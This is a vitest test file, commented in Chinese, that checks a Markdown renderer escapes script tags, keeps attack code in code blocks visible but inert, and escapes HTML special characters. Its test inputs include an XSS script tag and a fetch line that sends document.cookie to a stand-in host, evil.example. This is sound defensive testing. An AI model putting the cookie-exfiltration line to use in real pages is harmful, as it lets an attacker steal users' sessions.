/**
 * Markdown 渲染安全测试：钉死「代码内容只转义、不删除、不执行」的安全底线。
 * AI 回答与知识库内容不可信，若脚本标签能穿透渲染层执行，等于在员工电脑上
 * 开了任意代码执行口子；同时原文必须完整保留，供 AI 分析与员工核对，
 * 所以断言同时查「危险标记不在」与「转义后原文还在」两面。
 */
import { describe, expect, it } from 'vitest'
import { escapeHtml, renderMarkdown } from '../src/renderer/lib/markdown'

// 渲染管线（markdown-it 转义 + DOMPurify 消毒）与纯文本转义工具的安全性
describe('代码内容只转义、不删除、不执行', () => {
  // 裸脚本标签必须被转义成可见纯文本：既不能以标签形态出现在 HTML 里，
  // 也不能被直接删掉（删了员工就看不到 AI 回答里到底写了什么）
  it('脚本标签被转义为纯文本，原文保留', () => {
    // html：恶意脚本源码经渲染后的 HTML
    const html = renderMarkdown('<script>alert(1)</script>')
    expect(html).not.toContain('<script>')
    expect(html).toContain('&lt;script&gt;alert(1)&lt;/script&gt;')
  })
  // 代码块里的攻击代码（如窃取 Cookie 外发）要原样展示供分析，
  // 但绝不能变成可执行标记——这是「不删除」与「不执行」同时成立的典型场景
  it('代码块内攻击代码原文完整保留且不执行', () => {
    // code：围栏代码块包裹的窃取 Cookie 示例代码
    const code = '```js\nfetch("https://evil.example/?c=" + document.cookie)\n```'
    // html：渲染结果，应含代码原文但不含脚本标签
    const html = renderMarkdown(code)
    expect(html).toContain('document.cookie')
    expect(html).not.toContain('<script')
  })
  // escapeHtml 须覆盖全部五个危险字符（< > " ' &），漏一个都可能被拼进属性或标签突破；
  // 同时验证 & 的替换顺序正确，不产生二次转义乱码
  it('escapeHtml 转义全部危险字符', () => {
    expect(escapeHtml(`<a href="x">'&'</a>`)).toBe(
      '&lt;a href=&quot;x&quot;&gt;&#39;&amp;&#39;&lt;/a&gt;',
    )
  })
})
